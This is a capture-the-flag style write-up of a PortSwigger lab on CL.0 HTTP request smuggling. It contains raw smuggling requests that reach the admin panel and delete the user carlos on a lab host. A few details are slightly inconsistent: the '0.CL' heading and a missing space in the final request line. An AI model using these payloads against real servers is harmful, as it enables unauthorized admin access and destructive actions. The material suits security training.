---
title: "CL.0 Request Smuggling | PortSwigger"
description: >-
  CL.0 Request Smuggling notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CL.0 Request Smuggling

### 0.CL Request Smuggling

{% embed URL="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-0cl-request-smuggling" %}

#### **Lab Summary**

In this scenario, a **CL.0** vulnerability is exploited, where the back-end server ** ignores the Content-Length** header for some paths. This inconsistency allows to inject a second query into the body of a seemingly normal POST query.

#### **Identification of Vulnerable Point**

After a few tests, we find that the URL:

```
/resources/images/blog.svg
```

is treated differently by the backend:/
even if  Content-Length  is set to zero, the server receives **all provided content**, creating a perfect window for CL.0 based smuggling.

#### **Injection of a Hidden Request**

A minimum POST request is sent first to confirm the behavior:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a4f004a03a25bdd80191c85004500ba.web-security-academy.net
Content-Length: 0
```

Next, we take advantage of the fact that the back-end reads despite everything the content for it **smuggler a second request**, aimed at reaching the admin panel:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a4f004a03a25bdd80191c85004500ba.web-security-academy.net
Content-Length: 26


GET /admin HTTP/1.1
Test: A
```

The back-end interprets the injected part as an independent request and allows us to bypass the front-end restrictions.

<figure><img src="../../.gitbook/assets/{9411575B-E6DA-4D6E-8294-89DED4EF937F}.png" alt=""><figcaption></figcaption></figure>

#### **Deletion of the Carlos User**

Once access to the administration panel is confirmed, a similar request is injected to trigger the action:

```http
/admin/delete?username=carlos
```

This gives:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a4f004a03a25bdd80191c85004500ba.web-security-academy.net
Content-Length: 26


GET /admin/delete?username=carlosHTTP/1.1
Test: A
```

<figure><img src="../../.gitbook/assets/{3358F308-5C09-41F5-BD7A-09A4E5E082BD}.png" alt=""><figcaption></figcaption></figure>
